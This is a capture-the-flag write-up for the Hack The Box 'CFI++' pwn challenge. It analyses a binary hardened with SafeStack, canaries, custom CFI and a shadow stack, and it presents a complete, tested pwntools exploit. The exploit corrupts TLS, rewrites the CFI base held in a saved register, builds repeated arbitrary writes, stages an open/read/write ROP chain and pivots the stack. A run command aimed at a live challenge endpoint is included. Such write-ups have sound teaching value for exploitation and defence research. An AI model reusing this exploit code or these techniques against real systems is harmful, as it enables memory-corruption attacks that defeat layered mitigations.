---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-07-19
date_completed: 2026-07-19
tags:
  - htb
  - challenge
---

# CFI++

## Overview

> [!note] Challenge Scenario
>
> > Get a glimpse of the future where memory corruption is near impossible! We implemented the first cross-platform CFI implementation. Welcome to the future!
>
> The artifact is the amd64 ELF `pwn_cfi/challenge/cfi`. The supplied Ubuntu
> 22.04 Docker package exposes it through `socat`, with one fresh `execve` per
> connection. The goal is to read `flag.txt` despite Clang SafeStack, stack
> canaries, custom forward-edge CFI, and a separate custom shadow stack.

> [!info] Notes
>
> - **Ordinary callback overwrite:** callback 2 is reachable at `gets+0x60`, but
>   intact CFI permits only inert `boo` and `foo` targets.
> - **CFI arithmetic bypass:** exact inversion of the rotate/range predicate
>   proves there are no additional targets while the base register is intact.
> - **Default-stack local mapping:** top-down mmap placed read-only `ld-linux`
>   above the unsafe stack and falsely suggested that TLS was unreachable. The
>   live unlimited stack limit changes the layout.
> - **Canary leak or reconnect brute force:** no direct canary leak exists, and
>   `socat ... fork ... EXEC:` performs a fresh `execve` with fresh `AT_RANDOM`
>   for every connection. Neither technique is required once TLS is writable.
> - **Direct pivot write at `R`:** the unavoidable menu selector prefix corrupts
>   the active `read` return address at `R-8`; the pivot frame must be staged
>   higher, beginning at `R+0x18`.
>
> Use this technique when:
>
> - a SafeStack-protected overflow grows toward the top of its unsafe mapping;
> - the process has unlimited `RLIMIT_STACK`, which may switch Linux from the
>   expected top-down mmap layout to legacy bottom-up placement near TLS;
> - TLS corruption can modify both the unsafe-stack pointer and master canary;
> - an otherwise exact CFI check derives its range from a base held in a mutable
>   callee-saved register;
> - a bounded nested function can be redirected onto the safe stack and restore
>   selected saved registers without overwriting the shadow-stack token;
> - no libc leak is available, but PIE-relative syscall wrappers and bare gadgets
>   are sufficient for a BSS-based ORW chain.
>
> The core chain is: **TLS adjacency → SafeStack relocation → saved `r15` CFI-base
> rewrite → sustained menu arbitrary write → BSS ORW → higher safe-stack pivot**.
> The canary, forward-edge CFI, and shadow stack are all individually effective;
> their composition fails because the metadata and CFI base remain writable.

## Enumeration

The analyzed binary has SHA-256
`0ff6971c85f39d8b708caabe086bf1f191f1d5734ee9cbc731eca9fade835678`.
Its important PIE-relative locations are:

|   Offset | Symbol or object       | Purpose                                     |
| -------: | ---------------------- | ------------------------------------------- |
| `0x2ac0` | `boo.cfi`              | Real `boo` body                             |
| `0x2b30` | `foo.cfi`              | Real `foo` body                             |
| `0x2ba0` | `meme`                 | Unsafe-stack frame and `read(0, buf, 0x28)` |
| `0x2cd0` | `vuln`                 | Unsafe-stack frame and unbounded `gets`     |
| `0x3040` | `shadow_stack_preview` | PIE and safe-stack leak                     |
| `0x3430` | `main`                 | Menu and CFI-checked indirect calls         |
| `0x3680` | `boo`                  | Eight-byte CFI jump-table slot              |
| `0x3688` | `foo`                  | Eight-byte CFI jump-table slot              |
| `0x80c0` | `shstk`                | Writable custom shadow stack                |
| `0x84c0` | `shstk_stack_ptr`      | Custom shadow-stack index                   |

The relevant control flow is equivalent to:

```c
void vuln(void) {
    U0 = unsafe_stack_ptr;
    unsafe_stack_ptr = U0 - 0x30;
    *(uint64_t *)(U0 - 8) = fs_canary;
    shadow_push(return_address);
    gets(U0 - 0x30);                    // unbounded unsafe-stack write
    meme();
    shadow_check_and_pop(return_address);
    check_local_canary();
    unsafe_stack_ptr = U0;
}

void meme(void) {
    U0 = unsafe_stack_ptr;
    unsafe_stack_ptr = U0 - 0x30;
    *(uint64_t *)(U0 - 8) = fs_canary;
    shadow_push(return_address);
    read(0, U0 - 0x30, 0x28);
    shadow_check_and_pop(return_address);
    check_local_canary();
    unsafe_stack_ptr = U0;
}


int main(void) {
    T = unsafe_stack_ptr;
    M = T - 0x40;
    unsafe_stack_ptr = M;
    for (;;) {
        read(0, M, 0xf);
        choice = strtol(M, 0, 10);
        if (choice != 5) { preview(choice); continue; }
        *(T - 0x18) = boo;
        *(T - 0x10) = foo;
        cfi_call(*(T - 0x18));
        vuln();
        cfi_call(*(T - 0x10));
    }
}
```

Menu option 1 discloses a return address equal to `PIE+0x33e3` and a
safe-stack address `L`. Therefore:

```text
PIE = leaked_return - 0x33e3
R   = L + 0x58               # main's post-prologue safe rsp
```

## Vulnerability

> [!warning] Not recorded
> No vulnerability analysis was recorded in this writeup.

## Exploitation

### 1. Relocate the unsafe stack onto the safe stack

Set the TLS unsafe-stack pointer to `R-8`, where `R` is main's leaked
post-prologue safe `rsp`. When `vuln` invokes `meme`:

- `meme` reads 0x28 bytes beginning at `R-0x38`;
- its canary prologue writes the chosen master canary at `R-0x10`;
- `R-0x10` is also main's saved `r15`, the CFI jump-table base.

The long overflow writes callback 2 and the master canary to the same chosen
target. The second-stage `meme` input is only 0x20 bytes:

```text
R-0x38: R-0x30          self-referential canary value
R-0x30: target          meme saved r15
R-0x28: PIE+0x2d51      preserved return into vuln
R-0x20: next_write-2    restored main rbx
```

Stopping at 0x20 bytes preserves the unknown main shadow-stack token at
`R-0x18`. `vuln` also restores its original unsafe pointer from an untouched
saved `rbx`, so every next iteration can reach TLS again. This makes the
primitive sustainable rather than one-shot.

### 2. Rewrite the CFI base and obtain repeated arbitrary writes

If `r15=target`, the predicate computes `target-target=0`, so the selected
target passes. During staging, both callback 2 and the rewritten master
canary/CFI base are `PIE+0x3680` (`boo`). This is important because the next
iteration executes the mandatory callback 1 before entering `vuln`.

The restored main `rbx` controls the destination of its next 15-byte menu read.
Sending:

```python
b"5\0" + thirteen_controlled_bytes
```

still makes `strtol` select option 5 while placing 13 controlled bytes at the
requested address. Because `5\0` is written two bytes before each destination,
all chunks are emitted from high addresses to low addresses.

### 3. Stage bare-gadget ORW in BSS

No libc leak is required. The exploit stores:

- ROP chain at `PIE+0x8200`;
- `flag.txt\0` at `PIE+0x8400`;
- file output at `PIE+0x8600`.

Useful PIE gadgets and wrappers are:

```text
PIE+0x2746  pop rdi; ret
PIE+0x2b1a  pop rsi; ret
PIE+0x29b4  pop rcx; ret
PIE+0x2a70  pop rsp; pop r13; pop r14; pop r15; ret
PIE+0x2120  syscall@plt
```

The libc `syscall()` wrapper moves its fourth argument from `rcx` to `rdx`.
Consequently, the `pop rcx` gadget controls `rdx` after each wrapper call. The
chain performs:

```text
close(0)
open("flag.txt", 0)
read(0, PIE+0x8600, 0x100)
close(-1)                         # re-prime rdx with the output address
write(1, PIE+0x8600, 0x100)
exit(0)
```

After closing stdin, `open` predictably returns file descriptor 0.

### 4. Pivot from a higher safe-stack frame

Writing a pivot directly at `R` does not work. Its mandatory `5\0` prefix lands
at `R-2` and corrupts the active menu `read@plt` return address at `R-8`.

Instead, stage a frame at `R+0x18` and finally rewrite the CFI base to
`PIE+0x273e`:

```text
add rsp, 0x20; pop rbx; pop r14; pop r15; ret
```

Starting with `rsp=R-8`, this reaches the safely staged higher frame. Its return
enters `PIE+0x2a70`, which loads `rsp=PIE+0x8200` and starts the ORW chain.

### Mitigation analysis

### The ordinary callback overwrite is intentionally insufficient

The vulnerable buffer begins at `V=T-0x70`. The nearby unsafe-stack layout is:

| `gets` offset | Object            |
| ------------: | ----------------- |
|  `0x00..0x27` | Vulnerable buffer |
|  `0x28..0x2f` | `vuln` canary     |
|  `0x30..0x3f` | Main menu buffer  |
|  `0x58..0x5f` | Callback 1        |
|  `0x60..0x67` | Callback 2        |
|  `0x68..0x6f` | Main canary       |

This initially suggests a canary leak followed by a callback overwrite, but the
CFI predicate at both indirect calls is exact:

```c
x = ror64(target - (PIE + 0x3680), 3);
if (x > 1) ud1;
call target;
```

Algebraic inversion admits only `PIE+0x3680` (`boo`) and `PIE+0x3688` (`foo`).
Both are inert printing functions. There is no wraparound, truncation,
off-by-one, or unaligned arithmetic bypass while the CFI base remains intact.
Thus this is not a simple canary-leak/ret2libc challenge.

The BSS shadow stack independently protects return edges. The decisive weakness
is elsewhere: the unsafe stack can overrun into TLS, and the CFI jump-table base
is held in a mutable saved register (`r15`).

### Critical correction: unlimited stack changes the mmap layout

Testing under a normal local stack limit was misleading. With the default
8 MiB limit, the unsafe stack appeared in the top-down mmap layout with a
read-only loader mapping above it, so a sequential overflow seemed unable to
reach useful state.

The live process has `RLIMIT_STACK=unlimited`. Linux then selects the legacy
bottom-up mmap layout and places the SafeStack mapping immediately below the
thread-local storage/thread control block. The unbounded upward `gets` write can
therefore cross the top of the unsafe stack into TLS.

The proven live distance from the beginning of the `gets` buffer to `fs_base`
is `0x7b0`:

| `gets` offset | TLS field                                   |
| ------------: | ------------------------------------------- |
|       `0x700` | Locale pointer at `fs-0xb0`                 |
|       `0x790` | SafeStack unsafe-stack pointer at `fs-0x20` |
|       `0x7d8` | Master stack canary at `fs+0x28`            |

The locale pointer must be repaired because the next `strtol("5")` uses it.
Pointing it at `PIE+0x7e90` creates a sufficient fake locale: its member at
offset `+0x68` aliases `puts@GOT` at `PIE+0x7ef8`.

### Final exploit

The following is the tested input-only exploit. The `LOCAL` mode deliberately
sets an unlimited stack limit so that its mmap layout matches the vulnerable
live condition.

```python
#!/usr/bin/env python3
from pwn import *
import re
import sys
import os

context.binary = ELF("./pwn_cfi/challenge/cfi", checksec=False)
context.arch = "amd64"

HOST = args.HOST or "154.57.164.71"
PORT = int(args.PORT or 32441)

# vuln gets buffer -> fs base under RLIMIT_STACK=unlimited.
FS_DISTANCE = 0x7B0
OFF_LOCALE = FS_DISTANCE - 0xB0
OFF_USP = FS_DISTANCE - 0x20
OFF_CANARY = FS_DISTANCE + 0x28


MENU = b"5) Test our CFI implementation.\n> "
VULN_PROMPT = b"Provide some input for the buffer.\n> "
MEME_PROMPT = b"Just for the meme say 'unexploitable' three times ;)\n> "

def leak_layout(io):
    io.recvuntil(MENU)
    io.send(b"1\n")
    page = io.recvuntil(MENU)
    m = re.search(rb"(0x[0-9a-f]+) -->\s+\|\s+(0x[0-9a-f]+)", page)
    if not m:
        log.failure(page.decode("latin-1", "replace"))
        raise RuntimeError("failed to parse option-1 safe-stack/PIE leak")
    safe_leak = int(m.group(1), 16)
    ret_leak = int(m.group(2), 16)
    pie = ret_leak - 0x33E3
    # shadow_stack_preview leaks rsp+8. Relative to main's post-prologue rsp R,
    # that address is R-0x58.
    R = safe_leak + 0x58
    return pie, R


def overflow_payload(pie, R, target):
    p = bytearray(b"\0" * (OFF_CANARY + 8))

    # The post-vuln callback and master canary are deliberately identical:
    # meme's canary-copy writes target into main's saved-r15 slot, making the
    # CFI predicate evaluate target-target == 0.
    p[0x60:0x68] = p64(target)

    # Forge fs:-0xb0 as a fake __locale_struct. Its __ctype_b member (+0x68)
    # aliases puts@GOT (PIE+0x7ef8), which is adequate for strtol("5").
    p[OFF_LOCALE:OFF_LOCALE + 8] = p64(pie + 0x7E90)


    # Relocate meme's unsafe top to R-8. Its 0x28-byte read then starts at
    # R-0x38, while its prologue canary write lands at R-0x10 (main saved r15).
    p[OFF_USP:OFF_USP + 8] = p64(R - 8)
    p[OFF_CANARY:OFF_CANARY + 8] = p64(target)
    return bytes(p)

def prepare_cycle(io, pie, R, target, next_write=None):
    """Consume the normal vuln/meme inputs and return through target."""
    io.recvuntil(VULN_PROMPT)
    payload = overflow_payload(pie, R, target)
    if b"\n" in payload:
        raise RuntimeError("ASLR produced a newline byte in gets payload; retry")
    io.send(payload + b"\n")


    io.recvuntil(MEME_PROMPT)
    # Destination is R-0x38:
    #   +00 meme saved r14 -> self-reference at R-0x30
    #   +08 meme saved r15 -> target/master canary
    #   +10 meme return     -> vuln+0x81
    #   +18 vuln saved rbx  -> main rbx (next arbitrary-write address)
    # Send only 0x20 bytes so vuln saved r14/main's shadow-stack token at
    # R-0x18 is preserved.
    main_rbx = (next_write - 2) if next_write is not None else (pie + 0x8800)
    second = flat(R - 0x30, target, pie + 0x2D51, main_rbx)
    assert len(second) == 0x20
    io.send(second)


def write_operation(io, data):
    """main reads 15 bytes at rbx; '5\0' selects choice 5, leaving 13 bytes."""
    if len(data) > 13:
        raise ValueError("write operation exceeds 13 bytes")
    io.recvuntil(MENU)
    io.send(b"5\0" + data.ljust(13, b"\0"))

def rop_blob(pie):
    chain_addr = pie + 0x8200
    path_addr = pie + 0x8400
    out_addr = pie + 0x8600
    pop_rdi = pie + 0x2746
    pop_rsi = pie + 0x2B1A
    pop_rcx = pie + 0x29B4
    syscall = pie + 0x2120

    def sc(nr, a1, a3):
        return flat(pop_rdi, nr, pop_rsi, a1, pop_rcx, a3, syscall)


    # Entry is after `pop rsp; pop r13; pop r14; pop r15; ret`.
    chain = flat(0, 0, 0)
    if args.TEST:
        chain += sc(3, -1, path_addr)     # prime rdx with printable address
        chain += sc(1, 1, 9)             # write(1, "flag.txt\0", 9)
        chain += sc(60, 0, 0)
        return chain_addr, chain, path_addr, b"flag.txt\0"
    chain += sc(3, 0, 0)                 # close(0), leaves caller rdx=0
    chain += sc(2, path_addr, out_addr)  # open; mode ignored, primes rdx=buf
    chain += sc(0, 0, 0x100)             # read(0, buf, 0x100)
    chain += sc(3, -1, out_addr)         # close(-1), primes rdx=buf again
    chain += sc(1, 1, 0x100)             # write(1, buf, 0x100)
    chain += sc(60, 0, 0)                # exit(0)
    return chain_addr, chain, path_addr, b"flag.txt\0"


def chunk_writes(addr, blob):
    # High-to-low is mandatory: each operation also writes the selector bytes
    # "5\0" at addr-2, which would damage an already-written lower chunk.
    ops = []
    for off in range(0, len(blob), 13):
        ops.append((addr + off, blob[off:off + 13]))
    return list(reversed(ops))

def attempt():
    if args.LOCAL:
        root = os.path.abspath(".")
        io = process(["docker", "run", "--rm", "-i", "--platform", "linux/amd64",
                      "-v", root + ":/work:ro", "-w", "/work", "ubuntu:22.04",
                      "bash", "-lc", "ulimit -s unlimited; exec ./pwn_cfi/challenge/cfi"])
    else:
        io = remote(HOST, PORT)
    pie, R = leak_layout(io)
    log.info("PIE=%#x main_rsp=%#x", pie, R)


    chain_addr, chain, path_addr, path = rop_blob(pie)
    ops = chunk_writes(chain_addr, chain) + chunk_writes(path_addr, path)

    pop_rsp = pie + 0x2A70
    # Do not write at R itself: the mandatory selector prefix at R-2 would
    # corrupt read@plt's live return address at R-8. Instead use the larger
    # bare epilogue pivot. On entry (rsp=R-8), add rsp,0x20 reaches R+0x18;
    # three pops consume 0x18 bytes, ret takes R+0x30, and pop-rsp consumes
    # the chain pointer at R+0x38. All of these slots are safely above R.
    pivot_frame = flat(0, 0, 0, pop_rsp, chain_addr)
    ops += chunk_writes(R + 0x18, pivot_frame)
    if args.PIVOTTEST:
        # Diagnostic: add-rsp pivot should return straight into a fresh main.
        ops = chunk_writes(R + 0x18, flat(0, 0, 0, pie + 0x3430))


    # Enter the first normal vuln from the ordinary menu and select the first
    # arbitrary-write destination for the following main iteration.
    io.send(b"5\n")
    # Keep main's rewritten r15 at the canonical CFI base between cycles;
    # otherwise the next iteration's mandatory callback1=boo fails before vuln.
    benign = pie + 0x3680
    prepare_cycle(io, pie, R, benign, ops[0][0])

    for i, (addr, data) in enumerate(ops):
        log.info("write %d/%d -> %#x (%d bytes)", i + 1, len(ops), addr, len(data))
        write_operation(io, data)
        if i + 1 < len(ops):
            prepare_cycle(io, pie, R, benign, ops[i + 1][0])
        else:
            # Final normal vuln: rewrite CFI base to the bare add-rsp pivot.
            pivot = pie + 0x273E           # add rsp,0x20; pop rbx,r14,r15; ret
            prepare_cycle(io, pie, R, pivot, None)


    result = io.recvrepeat(5)
    print(result.decode("latin-1", "replace"))
    m = re.search(rb"HTB\{[^}\r\n]+\}", result)
    if m:
        log.success("FLAG: %s", m.group().decode())
        return m.group().decode()
    raise RuntimeError("pivot/ORW completed without an HTB flag")

if __name__ == "__main__":
    for n in range(1, 6):
        try:
            flag = attempt()
            sys.exit(0)
        except Exception as e:
            log.warning("attempt %d failed: %s", n, e)
    sys.exit(1)
```

### Execution and result

Run from the challenge directory:

```bash
python3 exploit.py HOST=154.57.164.71 PORT=32441
```

The endpoint above was the solved live instance and may no longer be active.
The exploit completed 33 staged writes, executed the high safe-stack pivot, and
printed:

```text
HTB{REDACTED}
```

> [!info] Tools Used
>
> - `python3`
> - `docker`
> - `pwntools`

## Flag

`HTB{...}`
